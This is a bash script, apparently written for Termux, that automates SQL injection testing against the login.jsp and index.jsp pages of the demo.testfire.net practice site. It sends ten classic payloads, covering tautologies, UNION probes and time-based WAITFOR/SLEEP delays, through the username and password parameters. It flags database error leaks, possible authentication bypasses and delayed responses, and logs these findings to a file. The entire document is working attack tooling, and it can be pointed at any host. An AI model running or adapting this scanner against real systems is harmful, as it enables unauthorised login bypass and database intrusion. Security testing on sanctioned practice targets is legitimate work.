#!/data/data/com.termux/files/usr/bin/bash
BASE="http://demo.testfire.net"
OUT="sqli_findings.txt"
: > "$OUT"

PAYLOADS=(
  "'"
  "' OR '1'='1"
  "' OR '1'='1' --"
  "\" OR \"1\"=\"1"
  "' UNION SELECT NULL--"
  "' AND 1=1--"
  "' AND 1=2--"
  "1' ORDER BY 1--"
  "'; WAITFOR DELAY '0:0:5'--"
  "' OR SLEEP(5)--"
)

TARGETS=("/login.jsp" "/index.jsp")

for t in "${TARGETS[@]}"; do
  for p in "${PAYLOADS[@]}"; do
    enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p" 2>/dev/null || echo "$p")
    url="${BASE}${t}?uid=${enc}&passw=${enc}"
    body=$(curl -s -m 15 -o - -w "\n__HTTP__%{http_code}__TIME__%{time_total}" "$url" 2>/dev/null)
    code=$(echo "$body" | grep -o '__HTTP__[0-9]*' | sed 's/__HTTP__//')
    ttime=$(echo "$body" | grep -o '__TIME__[0-9.]*' | sed 's/__TIME__//')
    resp=$(echo "$body" | sed 's/__HTTP__.*//')

    indicator="none"
    echo "$resp" | grep -qiE "sql syntax|mysql|ora-[0-9]|sqlite|odbc|jdbc|syntax error|unclosed quotation" && indicator="error_leak"
    echo "$resp" | grep -qiE "welcome|login successful|admin" && indicator="possible_auth_bypass"
    awk -v t="$ttime" 'BEGIN{exit !(t>4.5)}' && indicator="time_based_delay"

    if [ "$indicator" != "none" ]; then
      echo "[FINDING] target=$t payload=$(printf '%q' "$p") http=$code time=$ttime indicator=$indicator" | tee -a "$OUT"
    fi
  done
done

echo "=== SQLi test tamamlandi ==="
echo "Bulgu dosyasi: $(pwd)/$OUT"
wc -l "$OUT"
